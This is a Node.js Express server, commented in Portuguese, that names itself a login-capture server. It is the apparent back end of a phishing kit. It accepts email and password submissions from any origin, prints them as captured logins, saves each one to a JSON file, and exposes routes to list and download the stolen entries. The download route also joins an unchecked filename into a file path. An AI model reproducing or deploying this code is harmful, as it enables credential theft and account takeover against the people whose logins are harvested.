const express = require('express');
const fs = require('fs');
const path = require('path');

const app = express();
// Adicione isso no server.js
app.use((req, res, next) => {
  res.header('Access-Control-Allow-Origin', '*');
  res.header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.header('Access-Control-Allow-Headers', 'Content-Type, Authorization, X-Requested-With');
  
  if (req.method === 'OPTIONS') {
    res.status(200).end();
    return;
  }
  
  next();
});
app.use(express.json());

// Cria a pasta de logs se não existir
const logsDir = path.join(__dirname, 'logs');
if (!fs.existsSync(logsDir)) {
  fs.mkdirSync(logsDir, { recursive: true });
}

// Middleware para logs básicos
app.use((req, res, next) => {
  console.log(`[INFO] ${new Date().toISOString()} ${req.method} ${req.url} - ${req.ip}`);
  next();
});

// Rota raiz para teste
app.get('/', (req, res) => {
  res.send('<h1>Servidor de Captura de Login Ativo 🚀</h1><p>Envie POST para /capture</p>');
});

// Endpoint principal de captura
app.post('/capture', (req, res) => {
  const { email, password, userAgent, timestamp } = req.body;
  const ipAddress = req.headers['x-forwarded-for'] || req.socket.remoteAddress;

  const logEntry = {
    timestamp: timestamp || new Date().toISOString(),
    ipAddress,
    userAgent,
    email,
    password
  };

  // Mostra no console (aba "Logs" do Render)
  console.log('=========================================');
  console.log('🔥 NOVO LOGIN CAPTURADO');
  console.log('📧 Email:', email);
  console.log('🔒 Senha:', password);
  console.log('🌐 IP:', ipAddress);
  console.log('📱 Browser:', userAgent);
  console.log('=========================================');

  // Salva em arquivo JSON
  const logFile = path.join(logsDir, `login-${Date.now()}.json`);
  fs.writeFileSync(logFile, JSON.stringify(logEntry, null, 2));

  res.json({ 
    status: 'success', 
    message: 'Dados capturados e salvos!',
    id: Date.now() 
  });
});

// Rota para listar logs (opcional)
app.get('/logs', (req, res) => {
  const files = fs.readdirSync(logsDir);
  res.json({
    message: 'Listagem de logs capturados',
    total: files.length,
    files: files
  });
});

// Rota para baixar log específico (opcional)
app.get('/logs/download/:filename', (req, res) => {
  const filename = req.params.filename;
  const filePath = path.join(logsDir, filename);
  res.download(filePath, filename);
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
  console.log(`🚀 Servidor de Captura rodando na porta ${PORT}`);
});
